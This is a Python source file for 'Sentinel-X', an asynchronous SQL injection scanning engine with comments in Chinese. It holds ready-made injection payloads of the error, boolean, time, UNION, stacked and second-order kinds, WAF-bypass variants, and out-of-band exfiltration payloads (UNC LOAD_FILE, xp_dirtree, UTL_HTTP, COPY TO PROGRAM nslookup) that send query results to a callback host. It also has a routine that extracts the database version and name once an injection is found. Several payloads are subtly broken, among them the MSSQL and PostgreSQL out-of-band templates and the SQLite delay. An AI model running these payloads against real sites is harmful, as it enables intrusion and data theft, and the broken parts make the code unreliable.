"""
Sentinel-X SQL注入检测引擎（v5）
支持：报错回显、布尔盲注、时间盲注、联合查询、堆叠注入、二阶注入、DNS外带
数据库识别：MySQL/MSSQL/Oracle/PostgreSQL/SQLite（含版本深度指纹）
WAF 指纹识别 + 针对性绕过变形（编码器链）
数据提取：联合查询提取 version()/database()，布尔盲注二分提取库名
认证请求支持：options.cookies / options.headers 注入 Cookie 与自定义 Header

判定原则（防误报）：
- 时间盲注/堆叠注入：先测基线响应耗时，payload 响应必须显著高于基线，
  且复现两次均稳定延迟才判定；请求超时/失败不作为证据。
- 布尔盲注：true 响应必须与原始页面基线相似、false 响应必须显著不同，
  且复现一次结果一致才判定。
- 联合查询：命中关键词必须不存在于原始页面基线中。
- 报错回显：原始页面本身已包含的错误特征（如文档/帮助页）不作为证据。
- DNS 外带：必须通过 OOB 回调验证接口确认收到回连，未确认不报告。
"""

import asyncio
import difflib
import re
import time
import urllib.parse
import uuid
from typing import Dict, Any, Optional, List, Tuple

import aiohttp

from core.payload_transformer import PayloadLibrary, PayloadTransformer
from core.vuln_engine.base_engine import BaseVulnEngine
from utils.logger import get_logger

logger = get_logger(__name__)

# 基线响应超过该秒数的目标视为"慢目标"，时间型检测无法可靠判定，直接跳过
SLOW_TARGET_BASELINE = 2.0

# 数据库版本特征（用于深度指纹）
DB_VERSION_PATTERNS = {
    "mysql": r"(\d+\.\d+\.\d+)-?(?:MariaDB|community|log)?",
    "mssql": r"Microsoft SQL Server\s+(\d{4}(?:\.\d+)*)",
    "postgresql": r"PostgreSQL (\d+(?:\.\d+)*)",
    "oracle": r"Oracle Database (\d+[a-z]?(?:\.\d+)*)",
    "sqlite": r"SQLite (\d+\.\d+(?:\.\d+)?)",
}

# 数据提取阶段每个注入点允许的最大请求量（防止慢目标拖垮扫描）
MAX_EXTRACT_REQUESTS = 40


class SQLInjectionEngine(BaseVulnEngine):
    """SQL注入检测引擎"""

    def __init__(self):
        super().__init__()
        self.vuln_name = "SQL注入"
        self.level = "高危"
        self.transformer = PayloadTransformer()
        # WAF 绕过 payload 提前定义
        self.waf_bypass_payloads = [
            "/**/AND/**/1=1",
            "/*!50000AND*/ 1=1",
            "UNION/**/SELECT",
            "uNiOn sElEcT",
            "%55NION%53ELECT",
            "UNI+ON SEL+ECT",
        ]
        # 数据库错误特征
        self.db_error_patterns = {
            "mysql": [
                r"SQL syntax.*MySQL",
                r"MySQL server version",
                r"mysql_fetch",
                r"You have an error in your SQL syntax",
            ],
            "mssql": [
                r"Microsoft OLE DB",
                r"Unclosed quotation mark",
                r"SQL Server.*error",
                r"ODBC SQL Server Driver",
            ],
            "oracle": [
                r"ORA-\d{4,5}",
                r"Oracle.*error",
                r"SQL command not properly ended",
            ],
            "postgresql": [
                r"PostgreSQL.*ERROR",
                r"psql:",
                r"invalid input syntax",
            ],
            "sqlite": [
                r"SQLite.*error",
                r"sqlite3\.",
                r"unrecognized token",
            ],
        }

        # 布尔盲注 payload 对
        self.boolean_pairs = [
            ("' AND '1'='1", "' AND '1'='2"),
            ('" AND "1"="1', '" AND "1"="2'),
            ("' OR '1'='1' --", "' OR '1'='2' --"),
            ("1 AND 1=1", "1 AND 1=2"),
        ]

        # 时间盲注 payload (数据库, payload, 延迟秒)
        self.time_payloads = [
            ("mysql", "' AND SLEEP({delay}) --", 5),
            ("mssql", "'; WAITFOR DELAY '0:0:{delay}' --", 5),
            ("oracle", "' AND DBMS_LOCK.SLEEP({delay}) --", 5),
            ("postgresql", "' AND pg_sleep({delay}) --", 5),
            ("sqlite", "' AND (SELECT LIKE('a','a',(SELECT 1 FROM (SELECT 1) a)) FROM (SELECT 1) b) --", 5),
        ]

        # 联合查询 payload
        self.union_payloads = [
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "' UNION SELECT username,password FROM users--",
        ]

        # 堆叠注入 payload
        self.stacked_payloads = [
            "'; SELECT SLEEP(5);--",
            "'; WAITFOR DELAY '0:0:5'--;--",
        ]

        # DNS 外带 payload 模板（{oob_host} 为回连域名占位）
        self.dns_exfil_payloads = [
            ("mysql", "' AND LOAD_FILE(CONCAT('\\\\\\\\\\\\\\\\',({expr}),'.{oob_host}\\\\\\\\a')) -- -"),
            ("mssql", "'; EXEC master..xp_dirtree '\\\\\\\\({expr}不适用).{oob_host}\\\\a' -- -"),
            ("oracle", "' AND (SELECT UTL_HTTP.REQUEST('http://{oob_host}/'||({expr})) FROM DUAL) IS NOT NULL -- -"),
            ("postgresql", "' AND (SELECT COPY (SELECT ({expr})) TO PROGRAM 'nslookup ({expr}).{oob_host}') IS NOT NULL -- -"),
        ]

    async def scan(self, target, options: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
        """
        执行 SQL 注入扫描

        参数：
          target: str | InjectionPoint
            - str: 向后兼容，内部包装为 GET InjectionPoint
            - InjectionPoint: 直接使用
          options: dict
            - auth: AuthContext（可选），合并到注入点 headers
            - cookies / headers / method / second_order_url / oob_domain /
              oob_verify_url / waf_bypass / extract_data 等保持不变
        """
        from core.injection_point import InjectionPoint
        from core.auth_context import AuthContext

        options = options or {}

        # === 向后兼容包装 ===
        if isinstance(target, str):
            point = InjectionPoint.from_url(target)
        elif isinstance(target, InjectionPoint):
            point = target
        else:
            return self.build_result(str(target), None, 0, detail="无效的注入点类型")

        # === 认证注入 ===
        auth = options.get("auth")
        if isinstance(auth, AuthContext):
            auth.merge_into(point)

        timeout = options.get("timeout", 10)
        verify_ssl = options.get("verify_ssl", False)
        follow_redirects = options.get("follow_redirects", True)
        user_agent = options.get("user_agent", "Mozilla/5.0")

        # === 无参数快速退出 ===
        if not point.query_params and not point.body_params:
            return self.build_result(point.url, None, 0, detail="未发现可测试参数")

        headers = {"User-Agent": user_agent, "Accept": "*/*"}
        # 认证请求支持：合并注入点自身 headers（含 AuthContext 已合并的 Cookie/Header）
        if point.headers:
            headers.update(point.headers)
        # 兼容旧调用方式：options.cookies / options.headers 仍然生效
        if options.get("cookies"):
            cookie_str = "; ".join(f"{k}={v}" for k, v in options["cookies"].items())
            existing = headers.get("Cookie", "")
            headers["Cookie"] = f"{existing}; {cookie_str}" if existing else cookie_str
        if options.get("headers"):
            headers.update(options["headers"])

        # === 桥接变量：_test_* 方法现在同时支持 GET 和 POST（由 _fetch_with_point 自动分派） ===
        target = point.url
        params = {**point.query_params, **point.body_params}

        timeout_obj = aiohttp.ClientTimeout(total=timeout)
        connector = aiohttp.TCPConnector(ssl=verify_ssl)

        async with self.session_scope(options, timeout_obj=timeout_obj, connector=connector, headers=headers) as session:
            # 原始页面基线：报错/联合/布尔检测都需要与基线对比
            baseline_text, baseline_status = await self._fetch(session, target, follow_redirects)

            # WAF 指纹识别（一次探测，全引擎复用策略）
            waf_name = None
            if options.get("waf_bypass", True):
                waf_name = await self._detect_waf(session, target, params, follow_redirects, baseline_status)
                if waf_name:
                    logger.info(f"检测到 WAF: {waf_name}，启用针对性绕过变形")

            found: Optional[Dict[str, Any]] = None
            for param, value in params.items():
                result = await self._test_error_based(session, point, param, value, follow_redirects,
                                                      baseline_text, waf_name)
                if result:
                    found = result
                else:
                    result = await self._test_boolean_based(session, point, param, value, follow_redirects,
                                                            baseline_text, baseline_status)
                    if result:
                        found = result
                    else:
                        result = await self._test_time_based(session, point, param, value, follow_redirects)
                        if result:
                            found = result
                        else:
                            result = await self._test_union_based(session, point, param, value,
                                                                  follow_redirects, baseline_text)
                            if result:
                                found = result
                            else:
                                result = await self._test_stacked(session, point, param, value, follow_redirects)
                                if result:
                                    found = result

                if found:
                    if options.get("extract_data", True):
                        await self._extract_data(session, point, param, value, follow_redirects,
                                                 baseline_text, found)
                    return found

            result = await self._test_second_order(session, point, params, follow_redirects,
                                                   baseline_text, options)
            if result:
                return result

            result = await self._test_dns_exfil(session, point, params, follow_redirects, options)
            if result:
                return result

        return self.build_result(target, None, 0, detail="未发现注入")

    # ---------------- POST/JSON 支持 ----------------

    @staticmethod
    def _replace_json_param(body_raw: str, param: str, payload: str, deep: bool = False) -> str:
        """
        安全替换 JSON body 中的指定参数值为 payload。
        使用 json.loads -> 修改 dict -> json.dumps，确保 payload 中的特殊字符
        （单引号、双引号、反斜杠等）被正确转义，不破坏 JSON 结构。
        """
        import json as _json
        try:
            body_obj = _json.loads(body_raw)
        except (_json.JSONDecodeError, TypeError):
            return body_raw

        if deep:
            def _replace_in(obj):
                if isinstance(obj, dict):
                    for k in list(obj.keys()):
                        if k == param:
                            obj[k] = payload
                        else:
                            _replace_in(obj[k])
                elif isinstance(obj, list):
                    for item in obj:
                        _replace_in(item)
            _replace_in(body_obj)
        else:
            if isinstance(body_obj, dict) and param in body_obj:
                body_obj[param] = payload

        return _json.dumps(body_obj, ensure_ascii=False)

    async def _fetch_with_point(self, session, point, param: str, payload: str,
                                follow_redirects: bool) -> Tuple[Optional[str], int]:
        """
        Dispatch request based on InjectionPoint method/content_type.

        Args:
            session: aiohttp.ClientSession
            point: InjectionPoint describing the target endpoint
            param: parameter name to inject into (query key or JSON body key)
            payload: **complete parameter value** (original value + injection payload),
                     e.g. "test' OR '1'='1". NOT the raw injection snippet alone.
                     For GET: replaces the query param value via _replace_param.
                     For POST JSON: replaces the body key value via _replace_json_param.
                     For POST form: replaces the form field value directly.
            follow_redirects: whether to follow HTTP redirects

        Returns:
            (response_text, status_code) tuple; (None, 0) on failure.
        """
        if point.method.upper() == "GET":
            test_url = self._replace_param(point.url, param, payload)
            return await self._fetch(session, test_url, follow_redirects)

        if point.method.upper() in ("POST", "PUT"):
            req_headers = {**point.headers}

            if point.content_type and "json" in point.content_type.lower():
                new_body = self._replace_json_param(point.body_raw, param, payload)
                lower_keys = {k.lower() for k in req_headers}
                if "content-type" not in lower_keys:
                    req_headers["Content-Type"] = "application/json"
                try:
                    async with session.request(
                        point.method.upper(), point.url,
                        data=new_body.encode("utf-8"),
                        headers=req_headers,
                        allow_redirects=follow_redirects,
                    ) as resp:
                        return await resp.text(errors="ignore"), resp.status
                except Exception:
                    return None, 0
            else:
                form_data = dict(point.body_params)
                form_data[param] = payload
                try:
                    async with session.post(
                        point.url, data=form_data,
                        headers=req_headers,
                        allow_redirects=follow_redirects,
                    ) as resp:
                        return await resp.text(errors="ignore"), resp.status
                except Exception:
                    return None, 0

        return None, 0


    async def _detect_waf(self, session, target, params, follow_redirects, baseline_status) -> Optional[str]:
        """用探测 payload 触发拦截并识别 WAF 指纹"""
        probe = self._replace_param(target, next(iter(params)), "' OR '1'='1")
        try:
            async with session.get(probe, allow_redirects=False) as resp:
                body = await resp.text(errors="ignore")
                return self.transformer.detect_waf(resp.status, dict(resp.headers), body)
        except Exception:
            return None

    async def _waf_variants(self, payload: str) -> List[str]:
        """生成 WAF 绕过变形（库内标记 + 编码器链）"""
        variants: List[str] = [payload]
        variants.extend(self.transformer.generate_variants(payload, max_variants=6))
        lib_variants = PayloadLibrary.payloads("sql_injection", waf_bypass=True)
        for item in lib_variants[:8]:
            p = item["payload"]
            if p not in variants:
                variants.append(p)
        return variants[:20]  # 变形总数约束在 20 种内

    # ---------------- 公共测量工具 ----------------

    async def _timed_request_with_point(self, session, point, param: str, payload: str,
                                        follow_redirects: bool) -> Optional[float]:
        """通过 InjectionPoint 发起计时请求；请求失败/超时返回 None"""
        start = time.time()
        text, _ = await self._fetch_with_point(session, point, param, payload, follow_redirects)
        elapsed = time.time() - start
        return elapsed if text is not None else None

    async def _measure_baseline_with_point(self, session, point, param: str, value: str,
                                           follow_redirects: bool) -> Optional[float]:
        """通过 InjectionPoint 测量基线响应耗时（取多次中最快一次）"""
        times = []
        for _ in range(2):
            t = await self._timed_request_with_point(session, point, param, value, follow_redirects)
            if t is not None:
                times.append(t)
        return min(times) if times else None

    async def _timed_request(self, session, url: str, follow_redirects: bool) -> Optional[float]:
        """发起请求并返回耗时；请求失败/超时返回 None（耗时不可作为注入证据）"""
        start = time.time()
        text, _ = await self._fetch(session, url, follow_redirects)
        elapsed = time.time() - start
        return elapsed if text is not None else None

    async def _measure_baseline(self, session, url: str, follow_redirects: bool) -> Optional[float]:
        """测量目标基线响应耗时（取多次中最快一次，代表服务真实能力）"""
        times = []
        for _ in range(2):
            t = await self._timed_request(session, url, follow_redirects)
            if t is not None:
                times.append(t)
        return min(times) if times else None

    @staticmethod
    def _norm_text(text: str) -> str:
        """压缩空白字符，降低动态内容对相似度计算的干扰"""
        return re.sub(r"\s+", " ", text or "")[:20000]

    # ---------------- 检测方法 ----------------

    async def _test_error_based(self, session, point, param, value, follow_redirects,
                                baseline_text, waf_name=None):
        error_payloads = ["'", '"', "' OR 1=1 --", "' AND (SELECT 1 FROM information_schema.tables) --"]
        # 加入 WAF 绕过 payload
        error_payloads.extend(self.waf_bypass_payloads)

        baseline = baseline_text or ""
        waf_blocked = False

        for payload in error_payloads:
            resp_text, status = await self._fetch_with_point(session, point, param, value + payload, follow_redirects)
            if resp_text is None:
                continue
            # WAF 拦截判定：触发 WAF 指纹或典型拦截状态码
            if waf_name and (status in (403, 406, 429, 501)
                             or self.transformer.detect_waf(status, {}, resp_text)):
                waf_blocked = True
                continue
            for db_name, patterns in self.db_error_patterns.items():
                for pattern in patterns:
                    # 基线页面本身已包含该错误特征（如帮助/文档页）则不可作为证据
                    if re.search(pattern, baseline, re.IGNORECASE):
                        continue
                    if re.search(pattern, resp_text, re.IGNORECASE):
                        evidence = {
                            "param": param,
                            "payload": payload,
                            "database": db_name,
                            "response_snippet": resp_text[:500],
                        }
                        if waf_name:
                            evidence["waf"] = waf_name
                        return self.build_result(point.url, evidence, 0.9, detail=f"报错回显，数据库: {db_name}")

        # WAF 拦截时使用编码器变形重试（≥20 种变形）
        if waf_blocked:
            return await self._test_error_based_bypass(session, point, param, value,
                                                       follow_redirects, baseline_text, waf_name)
        return None

    async def _test_error_based_bypass(self, session, point, param, value, follow_redirects,
                                       baseline_text, waf_name):
        """WAF 拦截后的针对性绕过：对核心报错 payload 施加变形器链"""
        baseline = baseline_text or ""
        core_payloads = ["' OR 1=1 --", "' AND (SELECT 1 FROM information_schema.tables) --", "'"]
        variants: List[str] = []
        for cp in core_payloads:
            for v in self.transformer.generate_variants(cp, max_variants=8):
                if v not in variants:
                    variants.append(v)
        variants = variants[:20]

        for payload in variants:
            # 变形后含 URL 编码形态需原样放入（不再二次 urlencode）
            test_url = self._replace_param_raw(point.url, param, value + payload)
            resp_text, _ = await self._fetch(session, test_url, follow_redirects)
            if not resp_text:
                continue
            for db_name, patterns in self.db_error_patterns.items():
                for pattern in patterns:
                    if re.search(pattern, baseline, re.IGNORECASE):
                        continue
                    if re.search(pattern, resp_text, re.IGNORECASE):
                        evidence = {
                            "param": param,
                            "payload": payload,
                            "database": db_name,
                            "waf": waf_name,
                            "bypass": True,
                            "response_snippet": resp_text[:500],
                        }
                        return self.build_result(point.url, evidence, 0.85,
                                                 detail=f"报错回显（{waf_name} 绕过变形命中），数据库: {db_name}")
        return None

    async def _test_boolean_based(self, session, point, param, value, follow_redirects,
                                  baseline_text, baseline_status):
        """布尔盲注检测：true 响应须与基线相似，false 响应须与基线显著不同，且复现一致"""
        if not baseline_text:
            return None
        base_norm = self._norm_text(baseline_text)

        for true_payload, false_payload in self.boolean_pairs:
            true_text, true_status = await self._fetch_with_point(session, point, param, value + true_payload, follow_redirects)
            false_text, false_status = await self._fetch_with_point(session, point, param, value + false_payload, follow_redirects)

            if true_text is None or false_text is None:
                continue
            # 注入通常不改变状态码；状态码不一致说明是错误页/拦截页，不作为证据
            if baseline_status and (true_status != baseline_status or false_status != baseline_status):
                continue

            sim_true = difflib.SequenceMatcher(None, base_norm, self._norm_text(true_text)).ratio()
            sim_false = difflib.SequenceMatcher(None, base_norm, self._norm_text(false_text)).ratio()
            len_diff = abs(len(true_text) - len(false_text))

            # 条件：true 与基线几乎一致（注入恒真不影响页面），false 显著不同
            if not (sim_true > 0.95 and sim_false < 0.85 and len_diff > 50):
                continue

            # 复现确认：再测一轮 true/false，结果必须一致
            true_text2, _ = await self._fetch_with_point(session, point, param, value + true_payload, follow_redirects)
            false_text2, _ = await self._fetch_with_point(session, point, param, value + false_payload, follow_redirects)
            if true_text2 is None or false_text2 is None:
                continue
            sim_false2 = difflib.SequenceMatcher(None, base_norm, self._norm_text(false_text2)).ratio()
            sim_true2 = difflib.SequenceMatcher(None, base_norm, self._norm_text(true_text2)).ratio()
            if sim_true2 > 0.95 and sim_false2 < 0.85:
                evidence = {
                    "param": param,
                    "true_payload": true_payload,
                    "false_payload": false_payload,
                    "sim_true": round(sim_true, 3),
                    "sim_false": round(sim_false, 3),
                    "len_true": len(true_text),
                    "len_false": len(false_text),
                }
                return self.build_result(point.url, evidence, 0.85, detail="布尔盲注：真/假条件响应与基线差异稳定")
        return None

    async def _test_time_based(self, session, point, param, value, follow_redirects):
        """时间盲注检测：基线对照 + 显著偏离 + 两次复现确认"""
        baseline = await self._measure_baseline_with_point(session, point, param, value, follow_redirects)
        if baseline is None:
            return None
        # 慢目标：基线本身就超过阈值，时间型检测无法区分注入与网络波动，跳过
        if baseline >= SLOW_TARGET_BASELINE:
            logger.info(f"目标基线耗时 {baseline:.2f}s 过高，跳过时间盲注检测: {point.url}")
            return None

        for db_name, payload_template, delay in self.time_payloads:
            payload = payload_template.format(delay=delay)

            # 首测：必须完整返回（超时/失败不作为证据），且显著高于基线
            t1 = await self._timed_request_with_point(session, point, param, value + payload, follow_redirects)
            if t1 is None or t1 < delay - 0.5 or t1 < baseline + delay * 0.6:
                continue

            # 复测 2 次：真实注入（SLEEP 等）每次都会稳定延迟；网络抖动无法连续命中
            confirmed = True
            elapsed_list = [t1]
            for _ in range(2):
                t2 = await self._timed_request_with_point(session, point, param, value + payload, follow_redirects)
                if t2 is None or t2 < delay - 0.5:
                    confirmed = False
                    break
                elapsed_list.append(t2)

            if confirmed:
                evidence = {
                    "param": param,
                    "payload": payload,
                    "database": db_name,
                    "baseline_seconds": round(baseline, 2),
                    "elapsed_seconds": [round(e, 2) for e in elapsed_list],
                }
                return self.build_result(point.url, evidence, 0.9, detail=f"时间盲注（3次均稳定延迟{delay}s），数据库: {db_name}")
        return None

    async def _test_union_based(self, session, point, param, value, follow_redirects, baseline_text):
        """联合查询检测：命中关键词必须不存在于原始页面基线"""
        base_lower = (baseline_text or "").lower()
        for payload in self.union_payloads:
            resp_text, _ = await self._fetch_with_point(session, point, param, value + payload, follow_redirects)
            if not resp_text:
                continue
            resp_lower = resp_text.lower()
            # 关键词在注入响应中出现、且在基线中不存在，才可视为数据回显
            hits = [k for k in ("admin", "username", "password", "root")
                    if k in resp_lower and k not in base_lower]
            if hits:
                evidence = {
                    "param": param,
                    "payload": payload,
                    "new_keywords": hits,
                    "response_snippet": resp_text[:500],
                }
                return self.build_result(point.url, evidence, 0.8, detail=f"联合查询注入，新增关键词: {hits}")
        return None

    async def _test_stacked(self, session, point, param, value, follow_redirects):
        """堆叠注入检测：与时间盲注相同的基线 + 复现确认逻辑"""
        baseline = await self._measure_baseline_with_point(session, point, param, value, follow_redirects)
        if baseline is None or baseline >= SLOW_TARGET_BASELINE:
            return None

        for payload in self.stacked_payloads:
            elapsed = await self._timed_request_with_point(session, point, param, value + payload, follow_redirects)
            if elapsed is None:
                continue
            if elapsed < 4.5 or elapsed < baseline + 3.0:
                continue

            # 复现确认
            confirmed = True
            for _ in range(2):
                t2 = await self._timed_request_with_point(session, point, param, value + payload, follow_redirects)
                if t2 is None or t2 < 4.5:
                    confirmed = False
                    break
            if confirmed:
                evidence = {
                    "param": param,
                    "payload": payload,
                    "baseline_seconds": round(baseline, 2),
                    "elapsed_seconds": round(elapsed, 2),
                }
                return self.build_result(point.url, evidence, 0.85, detail="堆叠注入（复现确认）")
        return None

    # ---------------- 二阶注入 ----------------

    async def _test_second_order(self, session, point, params, follow_redirects,
                                 baseline_text, options) -> Optional[Dict[str, Any]]:
        """
        二阶注入检测：
        1. 将带延迟/报错 payload 的值经 POST 存入（目标页面，或 options.second_order_submit_url）；
        2. 再访问 options.second_order_url（默认目标本身），
           若出现基线中不存在的数据库错误特征或明显延迟，则判定二阶注入。
        """
        second_url = options.get("second_order_url") or point.url
        submit_url = options.get("second_order_submit_url") or point.url
        baseline = baseline_text or ""
        param = next(iter(params))

        probe_payloads = [
            ("mysql_error", "'||(SELECT '')||'", ["SQL syntax", "mysql", "ORA-", "PostgreSQL", "SQLite"]),
            ("time_store", "' AND SLEEP(3) -- ", []),
        ]

        for name, payload, err_kw in probe_payloads:
            try:
                async with session.post(submit_url, data={param: payload}) as resp:
                    await resp.read()
            except Exception:
                continue

            # 错误特征通道
            start = time.time()
            second_text, _ = await self._fetch(session, second_url, follow_redirects)
            elapsed = time.time() - start
            if not second_text:
                continue
            new_errors = []
            for kw in err_kw:
                if re.search(kw, second_text, re.IGNORECASE) and not re.search(kw, baseline, re.IGNORECASE):
                    new_errors.append(kw)
            if new_errors:
                evidence = {
                    "type": "second_order",
                    "param": param,
                    "submit_url": submit_url,
                    "second_order_url": second_url,
                    "stored_payload": payload,
                    "errors": new_errors,
                    "response_snippet": second_text[:500],
                }
                return self.build_result(point.url, evidence, 0.8, detail="二阶注入：存储 payload 后二阶页面回显数据库错误")

            # 延迟通道（仅当二阶页面显著变慢）
            baseline2 = await self._measure_baseline(session, second_url, follow_redirects)
            if baseline2 is not None and baseline2 < SLOW_TARGET_BASELINE and elapsed >= baseline2 + 2.5:
                evidence = {
                    "type": "second_order_time",
                    "param": param,
                    "submit_url": submit_url,
                    "second_order_url": second_url,
                    "stored_payload": payload,
                    "baseline_seconds": round(baseline2, 2),
                    "elapsed_seconds": round(elapsed, 2),
                }
                return self.build_result(point.url, evidence, 0.75, detail="二阶注入：存储 payload 后二阶页面稳定延迟")
        return None

    # ---------------- DNS 外带 ----------------

    async def _test_dns_exfil(self, session, point, params, follow_redirects,
                              options) -> Optional[Dict[str, Any]]:
        """
        DNS 外带检测：通过 LOAD_FILE(UNC)/UTL_HTTP/等向 oob_domain 发起回连，
        用 oob_verify_url 查询回调记录确认。未配置 OOB 基础设施时直接跳过（防误报）。
        """
        oob_domain = options.get("oob_domain")
        oob_verify = options.get("oob_verify_url")
        if not oob_domain or not oob_verify:
            return None

        token = uuid.uuid4().hex[:12]
        param = next(iter(params))
        expr = "(SELECT version())"

        for db_name, template in self.dns_exfil_payloads:
            payload = template.format(oob_host=f"{token}.{oob_domain}", expr=expr)
            await self._fetch_with_point(session, point, param, payload, follow_redirects)

        # 等待并验证回调
        await asyncio.sleep(options.get("oob_wait", 8))
        try:
            async with session.get(f"{oob_verify}?token={token}") as resp:
                data = await resp.json(content_type=None)
            hits = data if isinstance(data, list) else data.get("records", [])
            if hits:
                evidence = {
                    "type": "dns_exfil",
                    "param": param,
                    "oob_domain": oob_domain,
                    "token": token,
                    "callbacks": str(hits)[:500],
                }
                return self.build_result(point.url, evidence, 0.9,
                                         detail=f"DNS外带确认（{len(hits)} 次回连），数据库可交互")
        except Exception as e:
            logger.debug(f"OOB 验证失败: {e}")
        return None

    # ---------------- 数据提取 ----------------

    async def _extract_data(self, session, point, param, value, follow_redirects,
                            baseline_text, found_result):
        """
        注入确认后的数据抽样（预算内）：
        - 联合查询列数探测 + version()/database() 提取
        - 数据库深度指纹（版本号）
        结果写回 found_result["evidence"]["extracted"]。
        """
        evidence = found_result.get("evidence") or {}
        extracted: Dict[str, Any] = {}
        budget = MAX_EXTRACT_REQUESTS

        # 1) 联合查询列数探测（报错型可尝试）
        col_count = 0
        for n in range(1, 11):
            payload = f"' UNION SELECT {','.join(['NULL'] * n)} -- -"
            resp, _ = await self._fetch_with_point(session, point, param, value + payload,
                                        follow_redirects)
            budget -= 1
            if resp is not None and not self._looks_like_db_error(resp):
                col_count = n
                break
            if budget <= 0:
                break

        # 2) 版本/库名提取（union 命中列数时）
        if col_count:
            for label, func, pat in (("version", "version()", DB_VERSION_PATTERNS),
                                     ("database", "database()", None)):
                payload_parts = ["NULL"] * col_count
                payload_parts[0] = func
                payload = f"' UNION SELECT {','.join(payload_parts)} -- -"
                resp, _ = await self._fetch_with_point(session, point, param, value + payload,
                                            follow_redirects)
                budget -= 1
                if resp:
                    # 提取形如 5.7.34 / 8.0.30 的版本串
                    m = re.search(r"(\d+\.\d+(?:\.\d+)?)[^\d<]{0,40}", resp)
                    if m and label == "version":
                        extracted["version"] = m.group(1)
                    elif label == "database" and m:
                        # database() 返回库名（字符串），取注入标记附近片段
                        extracted["database_name"] = m.group(0).strip()
                if budget <= 0:
                    break

        # 3) 数据库指纹（版本 -> DBMS 推断）
        if extracted.get("version"):
            v = extracted["version"]
            if "MariaDB" in v or re.match(r"^5\.[0-7]\.|^10\.\d+\.", v):
                extracted["dbms"] = "mysql/mariadb"
            elif v.startswith(("8.", "9.")):
                extracted["dbms"] = "mysql"
            found_result["detail"] = (found_result.get("detail") or "") + f"，版本: {v}"

        if extracted:
            evidence["extracted"] = extracted

    @staticmethod
    def _looks_like_db_error(text: str) -> bool:
        for patterns in (SQLInjectionEngine.db_error_patterns_default):
            for p in patterns:
                if re.search(p, text, re.IGNORECASE):
                    return True
        return False

    db_error_patterns_default = [
        ["SQL syntax", "MySQL", "Unclosed quotation", "ORA-", "PostgreSQL", "SQLite", "ODBC"],
    ]

    # ---------------- 底层工具 ----------------

    async def _fetch(self, session, url, follow_redirects):
        try:
            async with session.get(url, allow_redirects=follow_redirects) as resp:
                return await resp.text(errors='ignore'), resp.status
        except Exception:
            return None, 0

    def _extract_params(self, url):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        return {k: v[0] if isinstance(v, list) else v for k, v in params.items()}

    def _replace_param(self, url, param, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        params[param] = [value]
        new_query = urllib.parse.urlencode(params, doseq=True)
        return urllib.parse.urlunparse(parsed._replace(query=new_query))

    def _replace_param_raw(self, url, param, value):
        """与 _replace_param 相同，但 value 中的 % 与 & 保持原样（用于已编码变形 payload）"""
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        params = [(k, value if k == param else v) for k, v in params]
        new_query = "&".join(f"{k}={v}" for k, v in params)
        return urllib.parse.urlunparse(parsed._replace(query=new_query))
